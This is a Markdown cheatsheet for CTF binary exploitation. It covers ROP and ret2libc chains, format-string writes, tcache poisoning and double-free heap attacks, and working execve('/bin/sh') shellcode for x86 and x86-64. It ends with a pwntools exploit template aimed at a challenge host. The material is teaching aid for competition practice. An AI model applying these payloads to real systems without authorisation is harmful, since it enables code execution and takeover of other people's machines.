# PWN CTF Cheatsheet

## 🔥 Quick Reference for Binary Exploitation

### Tool Usage

```bash
# Full analysis
python pwn_analyzer.py binary

# Quick security check
python pwn_analyzer.py binary -b -s

# Find gadgets
python pwn_analyzer.py binary -g 100

# Disassemble
python pwn_analyzer.py binary -d 100

# Memory layouts
python pwn_analyzer.py binary --stack --heap

# GOT/PLT
python pwn_analyzer.py binary --got
```

---

## 🎯 Exploitation Strategies

### No Protections (NX=No, Canary=No, PIE=No)
**Strategy:** Direct shellcode injection
```python
payload = shellcode + padding + return_to_buffer
```

### NX Enabled, No Canary, No PIE
**Strategy:** ret2libc or ROP chain
```python
payload = padding + pop_rdi + binsh + system
```

### All Protections (NX, Canary, PIE, Full RELRO)
**Strategy:** Information leak → bypass ASLR → ROP
1. Leak canary
2. Leak libc/pie base
3. Build ROP chain with leaked addresses

---

## 🔍 Finding Vulnerabilities

### Buffer Overflow
```python
# Find offset
pattern = cyclic(500)
# Send pattern, crash, note address
offset = cyclic_find(crash_addr)
```

### Format String
```python
# Test for format string
payload = "%x " * 20

# Leak stack
payload = "%{}$p".format(offset)

# Write arbitrary
payload = fmtstr_payload(offset, {target: value})
```

### Heap Overflow
```python
# Tcache poisoning
# 1. Free chunk A
# 2. Overflow to overwrite A->next
# 3. Malloc returns arbitrary address
```

---

## 🛠️ Common Gadgets (x86-64)

```assembly
# Function call gadgets
pop rdi; ret     # 1st argument
pop rsi; ret     # 2nd argument  
pop rdx; ret     # 3rd argument
pop rax; ret     # syscall number

# Stack pivot
pop rsp; ret
leave; ret

# System call
syscall; ret

# Alignment
ret
```

### Finding Gadgets
```bash
# Using ROPgadget
ROPgadget --binary binary --ropchain
ROPgadget --binary binary | grep "pop rdi"

# Using ropper
ropper --file binary --search "pop rdi"
ropper --file binary --chain "execve"

# Using our tool
python pwn_analyzer.py binary -g 100
```

---

## 📊 ret2libc Attack

### 1. Leak libc Address
```python
# Call puts(puts_got) to leak libc
payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main)  # Return to main

# Receive leak
leak = u64(io.recv(6).ljust(8, b'\x00'))
```

### 2. Calculate libc Base
```python
libc_base = leak - libc.symbols['puts']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
```

### 3. Call system("/bin/sh")
```python
payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(ret)  # Stack alignment
payload += p64(system)
```

---

## 🗃️ GOT Overwrite

### Requirements
- Partial RELRO (GOT writable)
- Arbitrary write primitive

### Steps
```python
# 1. Leak libc (optional, for system address)
# 2. Overwrite GOT entry
target_got = elf.got['function']  # e.g., puts
overwrite = libc.symbols['system']

# 3. Trigger overwritten function with "/bin/sh"
```

---

## 🏗️ Heap Exploitation

### Tcache Poisoning
```python
# 1. Allocate chunks
A = malloc(0x20)
B = malloc(0x20)

# 2. Free chunk A
free(A)

# 3. Overflow from B to overwrite A->next
overflow_payload = b'A' * 0x20 + p64(target_address)

# 4. Allocate twice to get target
malloc(0x20)  # Returns A
malloc(0x20)  # Returns target_address
```

### Double Free
```python
# glibc < 2.29 (before tcache key check)
free(A)
free(B)
free(A)  # Double free A

# Now can allocate A twice
```

### Unsorted Bin Attack
```python
# 1. Create chunk in unsorted bin (size > 0x80)
# 2. Overflow to overwrite unsorted bin fd
# 3. Triggers: target_address = main_arena + offset
```

---

## 🔑 Information Leaks

### Stack Leak
```python
# Format string
"%{}$p".format(stack_offset)

# Buffer over-read
# Just don't null-terminate
```

### Libc Leak
```python
# Call write/puts on GOT entry
puts(puts_got)

# Calculate libc base
libc_base = leak - libc.symbols['puts']
```

### PIE Leak
```python
# Leak any code address
# PIE base = leaked_addr & ~0xfff (page align)
```

### Canary Leak
```python
# Format string: canary is on stack
# Buffer over-read: read past buffer to canary
```

---

## 🐚 Shellcode

### Linux x86-64 execve("/bin/sh")
```python
# Using pwntools
shellcode = asm(shellcraft.amd64.linux.sh())

# Manual
shellcode = asm("""
    xor rsi, rsi
    push rsi
    mov rdi, 0x68732f6e69622f
    push rdi
    push rsp
    pop rdi
    xor rdx, rdx
    push 59
    pop rax
    syscall
""")
```

### Linux x86 execve("/bin/sh")
```python
shellcode = asm(shellcraft.i386.linux.sh())

# Manual
shellcode = asm("""
    xor ecx, ecx
    mul ecx
    push ecx
    push 0x68732f2f
    push 0x6e69622f
    mov ebx, esp
    mov al, 11
    int 0x80
""")
```

---

## 🧪 Testing & Debugging

### GDB Commands
```bash
# Pattern generation
gdb-peda$ pattern create 200
gdb-peda$ pattern offset 0x41414141

# View memory
x/20gx $rsp      # View stack (64-bit)
x/20wx $esp      # View stack (32-bit)

# Breakpoints
b *0x401234      # Break at address
b main           # Break at function

# Step through
si               # Step instruction
ni               # Next instruction
c                # Continue
```

### Checksec
```bash
checksec binary
pwn checksec binary
python pwn_analyzer.py binary -s
```

### Finding Strings
```bash
strings binary | grep "/bin/sh"
rabin2 -z binary
```

---

## 📚 Useful Resources

### Tools
- pwntools: https://github.com/Gallopsled/pwntools
- ROPgadget: https://github.com/JonathanSalwan/ROPgadget
- ropper: https://github.com/sashs/Ropper
- one_gadget: https://github.com/david942j/one_gadget
- libc-database: https://github.com/niklasb/libc-database

### Practice
- pwnable.kr: http://pwnable.kr/
- ROPemporium: https://ropemporium.com/
- pwn.college: https://pwn.college/
- Nightmare: https://guyinatuxedo.github.io/

### Learning
- how2heap: https://github.com/shellphish/how2heap
- CTF Wiki: https://ctf-wiki.org/
- LiveOverflow: https://www.youtube.com/c/LiveOverflow

---

## 💡 Pro Tips

1. **Always check file type first**: `file binary`
2. **Run checksec before anything**: Know your protections
3. **Use pwntools templates**: Don't reinvent the wheel
4. **Test locally first**: Much faster than remote
5. **Use GDB extensively**: Understanding is key
6. **Keep a gadget database**: Save time finding gadgets
7. **Learn libc versions**: Different versions, different offsets
8. **Automate repetitive tasks**: Script everything
9. **Read source if available**: Spot bugs faster
10. **Practice, practice, practice**: Pwning is a skill

---

## 🎓 Common Mistakes

❌ **Forgetting stack alignment**: Add extra `ret` gadget  
❌ **Wrong endianness**: Use p64/p32 correctly  
❌ **Off-by-one in offset**: Double-check with cyclic  
❌ **Not handling newlines**: Use `sendline` vs `send`  
❌ **Mixing local/remote**: Check addresses differ  
❌ **Ignoring output**: Read what binary prints  
❌ **Not testing payload locally**: Always test first  
❌ **Hardcoding addresses with PIE**: Leak first  
❌ **Forgetting null bytes**: Shellcode can't contain \x00  
❌ **Not checking constraints**: Stack, heap, permissions  

---

## 🔥 Quick Exploit Template

```python
#!/usr/bin/env python3
from pwn import *

# Config
binary = './challenge'
elf = ELF(binary)
context.binary = elf
context.log_level = 'info'

# Connection
def conn():
    if args.REMOTE:
        return remote('host', 1337)
    return process(binary)

# Exploit
def exploit():
    io = conn()
    
    # Stage 1: Leak (if needed)
    # payload1 = ...
    # io.sendline(payload1)
    # leak = u64(io.recv(6).ljust(8, b'\x00'))
    
    # Stage 2: Pwn
    payload = b'A' * offset
    # ... build payload ...
    
    io.sendline(payload)
    io.interactive()

if __name__ == '__main__':
    exploit()
```

---

Happy Pwning! 🔥
